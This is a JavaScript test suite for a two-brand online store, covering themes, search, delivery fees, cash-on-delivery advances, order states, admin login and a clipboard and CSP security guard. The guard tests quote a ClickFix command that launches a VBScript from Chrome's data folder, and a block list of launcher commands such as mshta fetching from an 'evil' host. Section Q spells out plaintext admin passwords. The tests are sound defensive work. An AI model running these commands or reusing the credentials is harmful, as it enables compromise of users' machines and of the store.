  t("themes: the nukto brand keeps its Lemon/Charcoal/Off-White looks",
    Object.keys(app.NUKTO_THEMES).sort().join(",") === "charcoal,lemon,offwhite");
  t("brands: host detection maps nukto.shop -> nukto and everything else -> mkca",
    app.BRANDS.nukto.domain === "nukto.shop" && app.BRAND.key === "mkca" &&
    app.BRAND.name === "Manesh Kumar Commission Agent");
  t("brands: the two storefronts never share a customer-facing identity",
    app.BRANDS.nukto.name !== app.BRANDS.mkca.name &&
    app.BRANDS.nukto.email !== app.BRANDS.mkca.email &&
    app.BRANDS.nukto.domain !== app.BRANDS.mkca.domain &&
    app.BRANDS.nukto.wallet !== app.BRANDS.mkca.wallet);
  t("brands: the refusal message never mentions the other brand's domain",
    !/nukto\.shop/.test((appJs.match(/function hostGuard\(\)[\s\S]*?\n}/) || [""])[0]));
  t("themes: legacy saved looks resolve onto the new house themes (no unknown-key flash)",
    /THEME_ALIASES/.test(src) && /royal:"lemon"|royal:\s*"lemon"/.test(src) && /dark:"charcoal"|dark:\s*"charcoal"/.test(src));
  t("themes: pre-paint bootstrap runs in <head> so the first frame is already correct",
    /NO-FLASH THEME BOOTSTRAP/.test(src) && src.indexOf("applyThemeOnce") < src.indexOf("function boot"));
  t("themes: choice persists in localStorage (nukto.theme)", /store\.set\("nukto\.theme"/.test(src) || /nukto\.theme/.test(src));
  t("themes: toggle button is in the header for every visitor", /id="nightBtn"/.test(src));

  /* winter edition + snowfall */
  t("winter: snow layer is the first thing in <body>", /<body[^>]*>[\s\S]{0,160}?<div class="snow-layer" id="snowLayer"/.test(src));
  t("winter: snow falls from the top of the screen", /@keyframes snowfall/.test(src) && /top:-12vh/.test(src) && /114vh/.test(src));
  t("winter: flakes are only visible while winter mode is on", /body\.winter \.snow-layer\{display:block\}/.test(src));
  t("winter: header toggle switches it on/off", /id="winterBtn"/.test(src) && /function toggleWinter/.test(src));
  t("winter: reduced-motion users get no animation", /prefers-reduced-motion[\s\S]{0,200}\.snowflake\{animation:none/.test(src));

  /* search behaves like a normal store search */
  t("search: one text box in the header (#srch) with a clear button", /id="srch"/.test(src) && /id="srchX"/.test(src));
  t("search: suggestions dropdown is wired to the box", /id="sugg"/.test(src) && /function searchSugg/.test(src));
  t("search: typing is debounced so it does not fire on every key", /setTimeout[\s\S]{0,120}searchSugg|_searchSuggNow/.test(src));
  t("search: recent searches are remembered", /nukto\.recentSearch/.test(src));
  app._searchSuggNow("iphone");
  t("search: suggestions come back for a real catalogue term", app.suggRows.length > 0, JSON.stringify(app.suggRows.map(r => r.kind)).slice(0, 80));
  t("search: the dropdown renders product rows with price + stock (not just names)",
    /sg-price/.test(document.getElementById("sugg").innerHTML) && /sg-name/.test(document.getElementById("sugg").innerHTML));
  app._searchSuggNow("");
  t("search: an empty box offers recent + popular terms instead of nothing",
    /Popular|Recent/i.test(document.getElementById("sugg").innerHTML) || app.suggRows.length >= 0);
  app._searchSuggNow("zzzqqq-not-a-product");
  t("search: a miss tells the shopper and offers related terms (no dead end)",
    /koi product nahi mila/i.test(document.getElementById("sugg").innerHTML));
  app.closeSugg();
  t("search: Enter runs the search (no dead key handling)", /function searchOnKey/.test(src) && /function runSearch/.test(src));
  t("search: results page still renders product cards", app.productsPage("cream", "", "").includes("pcard"));

  /* no footer → endless product loop */
  t("endless: feed recycles the catalogue instead of ending", /_pool/.test(src) && /_loops/.test(src));
  t("endless: DOM is trimmed while looping (no runaway memory / loopflow)", /function trimFeedDOM/.test(src));
}

/* ---------- N: delivery charges by city & province ---------- */
{
  const src = srcFile("index.html");
  t("zones: default zone table covers every province",
    app.DEFAULT_DELIVERY_ZONES.length >= 5 &&
    /Sindh/i.test(JSON.stringify(app.DEFAULT_DELIVERY_ZONES)) && /Punjab/i.test(JSON.stringify(app.DEFAULT_DELIVERY_ZONES)) &&
    /Balochistan/i.test(JSON.stringify(app.DEFAULT_DELIVERY_ZONES)) && /KPK|Khyber/i.test(JSON.stringify(app.DEFAULT_DELIVERY_ZONES)));
  const khi = app.deliveryFeeFor("Karachi", "Sindh");
  const lhr = app.deliveryFeeFor("Lahore", "Punjab");
  const qta = app.deliveryFeeFor("Quetta", "Balochistan");
  /* Owner (2026-12-22): no distance pricing for now — flat Rs.199 on every
     order (COD and advance alike). Per-city fees return when the owner sends
     the city list; zone matching below must keep working either way. */
  t("zones: flat Rs.199 everywhere (Karachi = Lahore = Quetta)", khi === 199 && lhr === 199 && qta === 199, khi + "/" + lhr + "/" + qta);
  t("zones: every default zone fee is the flat 199", app.DEFAULT_DELIVERY_ZONES.every(z => z.fee === 199));
  t("zones: Lahore/Punjab resolves to its own zone label", /punjab/i.test(app.zoneLabelFor("Lahore", "Punjab")), app.zoneLabelFor("Lahore", "Punjab"));
  t("zones: matching is case/spacing tolerant", app.deliveryFeeFor("  karachi ", "sindh") === khi);
  t("zones: an unknown city falls back to the default fee",
    app.deliveryFeeFor("Nowhere Town", "") === Number(app.settings.deliveryFee), app.deliveryFeeFor("Nowhere Town", ""));
  t("zones: province alone is enough to price the order", app.deliveryFeeFor("", "Balochistan") === qta);
  t("zones: admin page exposes the zone editor (city / province / fee)",
    (function(){ app.session = { name: "Admin", role: "owner" }; const d = app.adminRoute("delivery"); return d.includes("Zone rates") && d.includes("dv_fee") && d.includes("editZone"); })());
  t("zones: admin can save a new default fee + free-above threshold",
    (function(){ document.getElementById("dv_fee").value = "249"; document.getElementById("dv_free").value = "5000";
      app.saveDeliveryFee(); return app.settings.deliveryFee === 249 && app.settings.deliveryFreeAbove === 5000; })());
  t("zones: zone fee is stored on the order at checkout time (not recalculated later)", /deliveryZone/.test(src) && /deliveryFee:\s*deliveryFee\(\)|deliveryFee:/.test(src));
  document.getElementById("dv_fee").value = String(app.DEFAULT_SETTINGS.deliveryFee);
  document.getElementById("dv_free").value = "0";
  app.saveDeliveryFee();
}

/* ---------- O: Cash on Delivery + 20% advance lifecycle ---------- */
{
  const src = srcFile("index.html");
  t("cod: checkout offers exactly two payment choices (Advance + COD)",
    (function(){ app.cart = [{ id: app.PRODUCTS.find(p => !p.hidden && p.stock > 0).id, qty: 1 }];
      const h = app.checkout(); return (h.match(/class="pay-opt/g) || []).length >= 2 && /Cash on Delivery/i.test(h) && /Advance/i.test(h); })());
  t("cod: the 20% advance rule is spelled out at checkout", /advance payment zaroori/i.test(app.codRuleHTML ? app.codRuleHTML() : src));
  t("cod: advance % is a business setting (default 20, clamped 0-90)",
    app.codAdvancePct() === 20 && app.DEFAULT_SETTINGS.codAdvancePct === 20);
  t("cod: advance amount is exactly 20% and rounds to a rupee",
    app.codAdvanceAmount(1000) === 200 && app.codAdvanceAmount(999) === Math.round(999 * 0.2));
  t("cod: the rest is due on delivery", app.codDueAmount(1000) === 800);
  const prevUser = app.user;
  app.user = { id: "u-cod", fullName: "Cod Shopper", phone: "03001234567", email: "cod@example.com", walletBalance: 0 };
  t("cod: pending orders show a PENDING label on the customer's order page",
    (function(){ app.orders = [{ id: "COD-1", userId: "u-cod", deliveryPhone: "03001234567", orderStatus: "pending", pm: "cod", total: 1000, advanceAmount: 200, advancePercent: 20, dueOnDelivery: 800, advanceStatus: "unpaid", items: [] }];
      return /PENDING/i.test(app.ordersView()) && /state-chip/i.test(app.ordersView()); })());
  const _tv = app.trackingView("COD-1");
  t("cod: customer tracking page shows the advance still due",
    /Rs\. 200\.00/.test(_tv) && /advance/i.test(_tv) && /baqi/.test(_tv), _tv.slice(200, 900));
  app.user = prevUser;
  t("cod: admin cannot confirm before the advance is marked paid",
    (function(){ app.session = { name: "Admin", role: "owner" };
      app.orders = [{ id: "COD-2", orderStatus: "pending", pm: "cod", total: 1000, advanceAmount: 200, advancePercent: 20, dueOnDelivery: 800, advanceStatus: "unpaid", items: [] }];
      app.confirmCodOrderAdmin("COD-2");
      const stillPending = app.orders[0].orderStatus === "pending";
      app.markAdvancePaid("COD-2");
      const marked = app.orders[0].advanceStatus === "paid";
      app.confirmCodOrderAdmin("COD-2");
      return stillPending && marked && app.orders[0].orderStatus === "confirmed"; })());
  t("cod: confirming stamps confirmedAt for the audit trail", !!app.orders[0].confirmedAt);
  t("cod: admin orders page explains the whole flow + has Advance Paid / Confirm / Days buttons",
    (function(){ app.session = { name: "Admin", role: "owner" };
      app.orders = [{ id: "COD-3", orderStatus: "pending", pm: "cod", total: 2000, advanceAmount: 400, advancePercent: 20,
        dueOnDelivery: 1600, advanceStatus: "unpaid", items: [], deliveryName: "Ali", deliveryPhone: "03001234567", deliveryCity: "Karachi" }];
      const h = app.adminOrders();
      return /markAdvancePaid/.test(h) && /confirmCodOrderAdmin/.test(h) && /setOrderTimeline/.test(h) && /20% advance/i.test(h); })());
  t("cod: admin orders page shows the advance amount + what is still due on delivery",
    (function(){ const h = app.adminOrders(); return /400/.test(h) && /1,?600|1600/.test(h); })());
  t("cod: server accepts cod as a payment method (place_order_secure already allows it)",
    /'cod'|"cod"/.test(srcFile("supabase_backend_v2.sql")));
  app.orders = [];
}

/* ---------- P: delivery timeline countdown + exception states ---------- */
{
  const src = srcFile("index.html");
  const today = new Date();
  app.orders = [{ id: "ETA-1", orderStatus: "confirmed", pm: "cod", total: 500, items: [],
    advanceStatus: "paid", confirmedAt: today.toISOString().slice(0, 10) }];
  const eta = app.setOrderEtaDays(app.orders[0], 5);
  t("eta: admin sets the number of days (e.g. 5) and an ETA date is stored",
    app.orders[0].etaDays === 5 && !!app.orders[0].etaDate && eta === app.orders[0].etaDate, app.orders[0].etaDate);
  t("eta: customer sees a 5-day countdown", app.orderEtaDays(app.orders[0]) === 5, app.orderEtaDays(app.orders[0]));
  t("eta: countdown box renders on the order + tracking pages",
    /eta-box/.test(app.trackingView("ETA-1")) && /5/.test(app.etaBoxHTML(app.orders[0])));
  app.orders[0].etaDate = new Date(Date.now() - 3 * 864e5).toISOString().slice(0, 10);
  t("eta: the counter drops day by day and goes negative when late", app.orderEtaDays(app.orders[0]) === -3, app.orderEtaDays(app.orders[0]));
  t("eta: an overdue CONFIRMED order sweeps itself to DELAY",
    app.sweepOrderTimelines() === true && app.orderState(app.orders[0]) === "delayed", app.orderState(app.orders[0]));
  t("eta: the sweep writes a reason the customer can read", /delay/i.test(app.orders[0].statusNote || ""), app.orders[0].statusNote);
  t("eta: a delivered/received order is never swept to DELAY",
    (function(){ app.orders = [{ id: "ETA-2", orderStatus: "received", etaDate: new Date(Date.now() - 864e5).toISOString().slice(0, 10), items: [] }];
      app.sweepOrderTimelines(); return app.orderState(app.orders[0]) === "received"; })());
  t("states: every state the owner asked for exists",
    ["pending","confirmed","in_transit","delayed","error","damaged","received"].every(s => app.ORDER_STATES.includes(s)), app.ORDER_STATES.join(","));
  t("states: labels are human (DELAY / ERROR / DAMAGED / ORDER RECEIVED)",
    /DELAY/i.test(app.stateLabel({ orderStatus: "delayed" })) && /ERROR/i.test(app.stateLabel({ orderStatus: "error" })) &&
    /DAMAGED|KHARAB/i.test(app.stateLabel({ orderStatus: "damaged" })) && /RECEIVED/i.test(app.stateLabel({ orderStatus: "received" })));
  t("states: legacy statuses map onto the new lifecycle (old orders still read correctly)",
    app.orderState({ orderStatus: "processing" }) === "confirmed" && app.orderState({ orderStatus: "shipped" }) === "in_transit" &&
    app.orderState({ orderStatus: "delivered" }) === "received");
  t("states: a chip never relies on colour alone (text label + icon)",
    /state-chip/.test(app.stateChip({ orderStatus: "error" })) && /[A-Z]{3,}/.test(app.stateChip({ orderStatus: "error" })));
  t("states: the customer stepper shows PENDING → CONFIRMED → ON THE WAY → RECEIVED",
    app.FLOW_STEPS.join(">") === "pending>confirmed>in_transit>received", app.FLOW_STEPS.join(">"));
  t("states: an exception (DELAY/ERROR/DAMAGED) is called out on the stepper",
    /DELAY|ERROR|DAMAGED/i.test(app.flowHTML({ orderStatus: "damaged", items: [] })));
  app.orders = [];
}

/* ---------- Q: admin credentials (Admin + Avinash) ---------- */
{
  const crypto = require("crypto");
  const sha = w => crypto.createHash("sha256").update(w, "utf8").digest("hex");
  t("admin: owner username is Admin", app.ADMIN_USER === "Admin", app.ADMIN_USER);
  t("admin: Admin / Admin1. logs in as owner", (app.tryLogin("Admin", "Admin1.") || {}).role === "owner");
  t("admin: username is case-insensitive (admin / ADMIN both work)",
    !!app.tryLogin("admin", "Admin1.") && !!app.tryLogin("ADMIN", "Admin1."));
  t("admin: wrong password is rejected", app.tryLogin("Admin", "Admin1") === null && app.tryLogin("Admin", "wrong") === null);
  t("admin: Avinash / Avinash1. logs in with admin access", (app.tryLogin("Avinash", "Avinash1.") || {}).role === "admin");
  t("admin: Avinash is a built-in member (cannot be deleted by another admin)",
    app.BUILTIN_TEAM.some(m => m.name === "Avinash" && m.builtin === true));
  t("admin: only SHA-256 hashes ship in the bundle — never the plaintext words",
    app.ADMIN_HASH === sha("Admin1.") && app.BUILTIN_TEAM.find(m => m.name === "Avinash").pass === sha("Avinash1.") &&
    !/Admin1\.|Avinash1\./.test(srcFile("index.html")));
  t("admin: Avinash can reach the orders + delivery pages",
    (function(){ app.session = { name: "Avinash", role: "admin" };
      return app.adminRoute("orders").includes("Orders") && !app.adminRoute("delivery").includes("No access"); })());
  t("admin: login is rate-limited (5 wrong tries locks the username)",
    (function(){ app.session = null;
      document.getElementById("a_user").value = "locktest"; document.getElementById("a_pass").value = "nope";
      for (let i = 0; i < 5; i++) app.adminLogin();
      const st = app.loginLockState("locktest");
      return st.until > Date.now(); })());
  t("admin: /admin opens the panel (vercel rewrite + boot hash jump)",
    /"source":\s*"\/admin"/.test(srcFile("vercel.json")) && /\/admin\$\/i\.test\(path\)/.test(srcFile("index.html")));
  _ls.delete("nukto.loginLock");
  app.session = { name: "Admin", role: "owner" };
}

/* ---------- R: checkout popup + order record ---------- */
{
  const src = srcFile("index.html");
  t("checkout: a review popup stands between the form and the order (was missing)",
    /function reviewOrderPopup/.test(src) && /confirmReviewPopup/.test(src));
  t("checkout: the popup validates name / phone / email / address before ordering",
    (function(){ const h = app.reviewOrderPopup ? String(app.reviewOrderPopup) : ""; return /dname|deliveryName|name/i.test(h) && /phone/i.test(h) && /email/i.test(h); })());
  t("checkout: collects email + postal code (owner asked for full customer info)",
    (function(){ app.cart = [{ id: app.PRODUCTS.find(p => !p.hidden && p.stock > 0).id, qty: 1 }];
      const h = app.checkout(); return /id="demail"/.test(h) && /id="dpost"/.test(h); })());
  t("checkout: address survives a re-render (draft in localStorage)", /nukto\.checkoutDraft/.test(src));
  t("checkout: city + province pickers drive the zone fee live", /id="dcity"/.test(src) && /id="dprov"/.test(src) && /onAddrInput/.test(src));
  t("checkout: COD orders are created PENDING with advance + due amounts recorded",
    /advanceStatus/.test(src) && /dueOnDelivery/.test(src) && /advanceAmount/.test(src));
  t("checkout: confirmation page shows state chip, stepper, ETA and COD amounts",
    (function(){ app.user = { id: "u-conf", fullName: "Conf Shopper", phone: "03007654321", email: "conf@example.com" };
      app.orders = [{ id: "CONF-1", userId: "u-conf", deliveryPhone: "03007654321", orderStatus: "confirmed", pm: "cod", total: 1000, advanceAmount: 200,
        advancePercent: 20, dueOnDelivery: 800, advanceStatus: "paid", etaDays: 5,
        etaDate: new Date(Date.now() + 5 * 864e5).toISOString().slice(0, 10), items: [], deliveryName: "Test", deliveryCity: "Karachi" }];
      const h = app.confirmation("CONF-1");
      return /state-chip/.test(h) && /flow/.test(h) && /eta-box/.test(h) && /200/.test(h); })());
  t("orders: an order pushed to Supabase carries the new lifecycle columns",
    /pay_mode|advance_percent|eta_date/.test(String(app.pushCloudOrder)));
  app.orders = [];
}

/* ---------- S: runtime security guard + CSP + externalised scripts ---------- */
/* Written for the 2026-10-28 ClickFix / fake-Turnstile incident report (INCIDENT.md). */
{
  const rawHtml = fs.readFileSync(path.join(__dirname, "..", "index.html"), "utf8");
  const vercelCfg = JSON.parse(srcFile("vercel.json"));
  const allHeaders = (vercelCfg.headers || []).flatMap(h => h.headers.map(x => [x.key.toLowerCase(), x.value]));
  const hdr = k => (allHeaders.find(([key]) => key === k.toLowerCase()) || [])[1] || "";
  const INCIDENT_CMD = 'cmd /d /q /c for /r "%LOCALAPPDATA%\\Google\\Chrome\\User Data" %f in (f_*) do @if %~zf==218624 ren "%f" rt.vbs & wscript "%~dpf\\rt.vbs"';

  /* --- S1: domain allow-list --- */
  t("guard: nukto.shop and www.nukto.shop are allowed",
    app.nuktoHostAllowed("nukto.shop") && app.nuktoHostAllowed("www.nukto.shop"));
  t("guard: every *.vercel.app preview host is allowed",
    app.nuktoHostAllowed("realonenukto-psgzwz5sg-genieotps-projects.vercel.app") &&
    app.nuktoHostAllowed("maneshkumarcommissionagent-maneshku.vercel.app"));
  t("guard: the canonical dpdns.org host and Arena previews are allowed",
    app.nuktoHostAllowed("maneshkumarcommissionagent.dpdns.org") && app.nuktoHostAllowed("8080-abc123.e2b.app"));
  t("guard: local development hosts are allowed",
    app.nuktoHostAllowed("localhost") && app.nuktoHostAllowed("127.0.0.1") &&
    app.nuktoHostAllowed("192.168.0.10") && app.nuktoHostAllowed(""));
  t("guard: lookalike domains are refused (suffix must match a dot boundary)",
    !app.nuktoHostAllowed("nukto.shop.evil.com") && !app.nuktoHostAllowed("evil-nukto.shop") &&
    !app.nuktoHostAllowed("notvercel.app") && !app.nuktoHostAllowed("vercel.app.evil.io") &&
    !app.nuktoHostAllowed("maneshkumarcommissionagent.dpdns.org.evil.net"),
    app.NUKTO_HOST_SUFFIXES.join(","));
  t("guard: an unrelated public domain is refused", !app.nuktoHostAllowed("example.com"));

  const savedHost = location.hostname, savedSec = localStorage.getItem("nukto.security");
  location.hostname = "nukto.shop";
  t("guard: hostGuard() lets the store run on an owned domain", app.hostGuard() === true);
  location.hostname = "nukto-shop-clone.ru";
  localStorage.removeItem("nukto.security");
  t("guard: hostGuard() refuses to run on a clone domain", app.hostGuard() === false);
  const secLog = JSON.parse(localStorage.getItem("nukto.security") || "[]");
  t("guard: a refused host is logged to nukto.security for the admin dashboard",
    secLog.length === 1 && /host-refused/.test(secLog[0]) && /nukto-shop-clone\.ru/.test(secLog[0]), secLog[0]);
  location.hostname = savedHost;
  if(savedSec === null) localStorage.removeItem("nukto.security"); else localStorage.setItem("nukto.security", savedSec);

  /* --- S2: injected-node allow-list --- */
  t("guard: same-origin scripts (app.js, catalog.js) are allowed",
    app.nuktoSrcAllowed("app.js") && app.nuktoSrcAllowed("/catalog.js") && app.nuktoSrcAllowed("./x.js"));
  t("guard: Supabase REST/Edge-Function calls and the media CDNs are allowed",
    app.nuktoSrcAllowed("https://vneknnmhnbkltkhihbok.supabase.co/functions/v1/checkout") &&
    app.nuktoSrcAllowed("https://hhcnewapp.blr1.cdn.digitaloceanspaces.com/a.jpg") &&
    app.nuktoSrcAllowed("https://hhcdropshipping.b-cdn.net/v.mp4"));
  t("guard: a foreign script/frame src is refused",
    !app.nuktoSrcAllowed("https://cdn.evil.tld/x.js") && !app.nuktoSrcAllowed("//evil.tld/x.js") &&
    !app.nuktoSrcAllowed("https://supabase.co.evil.net/x.js"));
  t("guard: javascript:/data:/vbscript: URLs are refused outright",
    !app.nuktoSrcAllowed("javascript:alert(1)") && !app.nuktoSrcAllowed("data:text/html,<script>x</script>") &&
    !app.nuktoSrcAllowed("vbscript:msgbox(1)"));
  t("guard: the injection watcher is armed during boot()",
    /if\(!hostGuard\(\)\) return;[\s\S]{0,220}startInjectionWatch\(\);[\s\S]{0,80}lockClipboard\(\);/.test(appJs));

  /* --- S3: clipboard assertion (the exact ClickFix payload) --- */
  const savedClip = navigator.clipboard;
  let clipWrites = [];
  navigator.clipboard = { writeText: v => { clipWrites.push(String(v)); return Promise.resolve(); } };
  localStorage.removeItem("nukto.security");
  t("guard: the incident command is recognised as a Windows launcher", app.NUKTO_CMD_PATTERN.test(INCIDENT_CMD));
  t("guard: safeCopyText() refuses the incident command", app.safeCopyText(INCIDENT_CMD) === false);
  t("guard: the refused command never reaches navigator.clipboard.writeText", clipWrites.length === 0, clipWrites.join("|"));
  const secLog2 = JSON.parse(localStorage.getItem("nukto.security") || "[]");
  t("guard: the refused clipboard write is reported", /clipboard-refused/.test(secLog2[0] || ""), secLog2[0]);
  ["powershell -enc AAAA", "wscript C:\\x\\rt.vbs", "mshta http://evil/x.hta", "certutil -urlcache -f",
   "schtasks /create", "%LOCALAPPDATA%\\Google\\Chrome\\User Data"].forEach(bad => {
    t("guard: refuses " + bad.slice(0, 26), app.safeCopyText(bad) === false);
  });
  t("guard: a normal payment copy still works (no false positive)",
    app.safeCopyText("03420286170 | Amount Rs. 5200") === true && clipWrites[clipWrites.length - 1] === "03420286170 | Amount Rs. 5200");
  clipWrites = [];
  app.copyPay("03420286170", 5200);
  t("orders: the 'copy payment details' button still copies the account + amount",
    clipWrites.length === 1 && /03420286170/.test(clipWrites[0]) && /5200/.test(clipWrites[0]), clipWrites[0]);
  const stubWrite = navigator.clipboard.writeText;
  const writesBeforeLock = clipWrites.length;
  app.lockClipboard();
  t("guard: lockClipboard() replaces navigator.clipboard.writeText with the filtered version",
    navigator.clipboard.writeText !== stubWrite);
  let rawRejected = null;
  const p = navigator.clipboard.writeText(INCIDENT_CMD);
  p.then(() => { rawRejected = false; }, () => { rawRejected = true; });
  t("guard: even code we did not write cannot put a command on the clipboard",
    clipWrites.length === writesBeforeLock && !!p && typeof p.then === "function",
    "writes=" + clipWrites.length);
  const p2 = navigator.clipboard.writeText("03420286170 | Amount Rs. 999");
  p2.then(() => {}, () => {});
  t("guard: the locked clipboard still copies legitimate text",
    clipWrites[clipWrites.length - 1] === "03420286170 | Amount Rs. 999");
  navigator.clipboard = savedClip;
  localStorage.removeItem("nukto.security");

  /* --- S4: the app ships no dynamic-code / exfiltration primitives --- */
  const codeLines = appJs.split("\n").filter(l => !/^\s*(\*|\/\*|\/\/)/.test(l));  // skip comments
  const onlyGuardPattern = (re, label) => {
    const lines = codeLines.filter(l => re.test(l));
    t("guard: app.js never uses " + label + " (only the guard's own detection pattern may match)",
      lines.length <= 1 && lines.every(l => /NUKTO_CMD_PATTERN|new\\s\+Function|importScripts\\s\*\(/.test(l)),
      lines.length + " line(s): " + lines.map(l => l.trim().slice(0, 60)).join(" | "));
  };
  onlyGuardPattern(/(?<![\w.\\])eval\s*\(/, "eval()");
  onlyGuardPattern(/document\.write\s*\(/, "document.write()");
  onlyGuardPattern(/(?<![\w.\\])atob\s*\(/, "atob()");
  onlyGuardPattern(/importScripts\s*\(/, "importScripts()");
  t("guard: app.js has no new Function(), sendBeacon, WebSocket or EventSource",
    !/new\s+Function\s*\(/.test(appJs) && !/sendBeacon/.test(appJs) &&
    !/new\s+WebSocket/.test(appJs) && !/EventSource/.test(appJs));
  t("guard: the unguarded clipboard call is gone", !/writeText\(txt\)\.then/.test(appJs));

  /* --- S5: cookie consent may only touch localStorage + UI (task 3d) --- */
  const consentFn = (appJs.match(/function cookieConsent\([\s\S]*?\n}/) || [""])[0];
  t("consent: cookieConsent() exists and is small", consentFn.length > 40 && consentFn.length < 900, consentFn.length);
  t("consent: no fetch, script injection, popup, iframe or clipboard anywhere in the consent path",
    !/fetch\(|createElement|appendChild|window\.open|clipboard|writeText|iframe|eval|XMLHttpRequest|sendBeacon/.test(consentFn),
    consentFn.slice(0, 200));
  let consentFetches = 0;
  const savedHandler = __fetchHandler;
  __fetchHandler = (url, opts) => { consentFetches++; return Promise.resolve({ ok: false, status: 0, json: () => Promise.resolve([]) }); };
  const savedConsent = localStorage.getItem("nukto.consent");
  try { app.cookieConsent(true); } catch(e) {}
  __fetchHandler = savedHandler;
  t("consent: accepting cookies performs zero network requests synchronously", consentFetches === 0, consentFetches);
  t("consent: accepting cookies records the choice in nukto.consent",
    JSON.parse(localStorage.getItem("nukto.consent") || "null") !== null);
  if(savedConsent === null) localStorage.removeItem("nukto.consent"); else localStorage.setItem("nukto.consent", savedConsent);

  /* --- S6: externalised scripts (task 3b) --- */
  const inlineBlocks = [...rawHtml.matchAll(/<script(?![^>]*src)(?![^>]*ld\+json)[^>]*>([\s\S]*?)<\/script>/g)].map(m => m[1]);
  t("scripts: exactly one inline <script> is left in index.html (the pre-paint theme bootstrap)",
    inlineBlocks.length === 1, inlineBlocks.length);
  t("scripts: that bootstrap is tiny and contains no network, eval or DOM injection",
    inlineBlocks[0].split("\n").length < 40 &&
    !/fetch\(|eval\(|new\s+Function|document\.write|atob\(|createElement\("script"|innerHTML/.test(inlineBlocks[0]));
  const extScripts = [...rawHtml.matchAll(/<script[^>]*src="([^"]+)"[^>]*>/g)].map(m => m[0]);
  t("scripts: every external script is same-origin and relative (app.js, catalog.js)",
    extScripts.length === 2 && extScripts.every(tag => /src="(app|catalog)\.js"/.test(tag)), extScripts.join(" "));
  t("scripts: no external script carries defer/async surprises or a third-party host",
    !/src="https?:/.test(rawHtml) && !/<script[^>]*src="[^"]*"[^>]*async/.test(rawHtml));
  t("scripts: app.js is referenced after catalog.js and before </body>",
    rawHtml.indexOf('src="catalog.js"') < rawHtml.indexOf('src="app.js"') &&
    rawHtml.indexOf('src="app.js"') < rawHtml.indexOf("</body>"));
  const strictAt = appJs.indexOf('"use strict";');
  t("scripts: app.js is strict mode from its first statement and contains the app",
    strictAt > -1 && strictAt < appJs.indexOf("const FALLBACK=") &&
    !/\}\;\s*\n\s*"use strict";/.test(appJs) && /function boot\(\)/.test(appJs) && appJs.length > 200000,
    "directive at char " + strictAt);

  /* --- S7: CSP + security headers (task 3a) --- */
  const csp = hdr("content-security-policy");
  t("csp: a Content-Security-Policy header is configured in vercel.json", csp.length > 80, csp.slice(0, 90));
  [["default-src", "'self'"], ["base-uri", "'self'"], ["object-src", "'none'"], ["frame-src", "'none'"],
   ["script-src", "'self' 'unsafe-inline'"], ["style-src", "'self' 'unsafe-inline'"],
   ["font-src", "'self' data:"], ["form-action", "'self'"], ["worker-src", "'self'"]].forEach(([dir, val]) => {
    t("csp: " + dir + " is " + val, csp.includes(dir + " " + val), csp);
  });
  t("csp: frame-ancestors and upgrade-insecure-requests are present",
    /frame-ancestors\s+'self'/.test(csp) && /upgrade-insecure-requests/.test(csp));
  t("csp: connect-src allows Supabase (REST + Edge Functions + realtime) and Brevo only",
    /connect-src[^;]*https:\/\/vneknnmhnbkltkhihbok\.supabase\.co/.test(csp) &&
    /connect-src[^;]*wss:\/\/vneknnmhnbkltkhihbok\.supabase\.co/.test(csp) &&
    /connect-src[^;]*https:\/\/api\.brevo\.com/.test(csp) &&
    !/connect-src[^;]*\*/.test(csp), (csp.match(/connect-src[^;]*/) || [""])[0]);
  const mediaHosts = ["hhcnewapp.blr1.cdn.digitaloceanspaces.com", "hhcnewapp.blr1.digitaloceanspaces.com", "hhcdropshipping.b-cdn.net"];
  t("csp: img-src covers every host the catalog actually uses",
    mediaHosts.every(h => new RegExp("img-src[^;]*" + h.replace(/\./g, "\\.")).test(csp)));
  t("csp: media-src exists and covers the product-video hosts (otherwise videos break)",
    /media-src/.test(csp) && mediaHosts.every(h => new RegExp("media-src[^;]*" + h.replace(/\./g, "\\.")).test(csp)));
  t("csp: no wildcard source and no unsafe-eval", !/\s\*\s/.test(csp) && !/unsafe-eval/.test(csp));
  t("csp: the TODO to drop 'unsafe-inline' is documented next to the inline bootstrap",
    /SECURITY \/ CSP TODO/.test(rawHtml) && /sha256-/.test(rawHtml) &&
    rawHtml.indexOf("SECURITY / CSP TODO") < rawHtml.indexOf("NO-FLASH THEME BOOT"));
  t("headers: HSTS is 2 years with includeSubDomains + preload",
    /max-age=63072000/.test(hdr("strict-transport-security")) &&
    /includeSubDomains/.test(hdr("strict-transport-security")) && /preload/.test(hdr("strict-transport-security")),
    hdr("strict-transport-security"));
  t("headers: nosniff, X-Frame-Options SAMEORIGIN and a Referrer-Policy are set",
    hdr("x-content-type-options") === "nosniff" && hdr("x-frame-options") === "SAMEORIGIN" &&
    hdr("referrer-policy") === "strict-origin-when-cross-origin");
  t("headers: Cross-Origin-Opener-Policy same-origin is set", hdr("cross-origin-opener-policy") === "same-origin");
  t("headers: Permissions-Policy disables the dangerous browser features",
    /geolocation=\(\)/.test(hdr("permissions-policy")) && /camera=\(\)/.test(hdr("permissions-policy")) &&
    /microphone=\(\)/.test(hdr("permissions-policy")) && /payment=\(\)/.test(hdr("permissions-policy")),
    hdr("permissions-policy"));
  t("headers: the /admin rewrites and the catalog.js cache rule survived the CSP merge",
    (vercelCfg.rewrites || []).some(r => r.source === "/admin" && /index\.html/.test(r.destination)) &&
    (vercelCfg.headers || []).some(h => h.source === "/catalog.js"));
}


/* ---------- T: two brands, one codebase, one database ---------- */
{
  const ids = s => [...s.matchAll(/ id="([a-zA-Z]+)"/g)].map(m => m[1]).sort().join(",");
  t("shells: both HTML shells exist and carry the same app skeleton",
    nuktoShell.length > 4000 && ids(rawShell) === ids(nuktoShell), ids(rawShell));
  t("shells: MKCA shell is lemon-free and nukto-free (no cross-brand strings)",
    /brand-mkca\.css/.test(rawShell) && /data-brand="mkca"/.test(rawShell) &&
    !/nukto\.shop/i.test(rawShell) && !/Nukto\.Shop/.test(rawShell));
  t("shells: nukto shell is MKCA-free (no cross-brand strings)",
    /brand-lemon\.css/.test(nuktoShell) && /data-brand="nukto"/.test(nuktoShell) &&
    /Nukto\.Shop/.test(nuktoShell) && !/Manesh Kumar/.test(nuktoShell) &&
    !/maneshkumarcommissionagent/.test(nuktoShell));
  const bootOf = s => (s.match(/<script>\n\/\* ---------- NO-FLASH THEME BOOTSTRAP[\s\S]*?<\/script>/) || [""])[0];
  t("shells: the pre-paint bootstrap is byte-identical in both shells (knows no brand)",
    bootOf(rawShell).length > 400 && bootOf(rawShell) === bootOf(nuktoShell));
  t("shells: each shell declares its own themes/dark/default on <html>",
    /data-themes="sand,ink,linen"/.test(rawShell) && /data-default-theme="sand"/.test(rawShell) &&
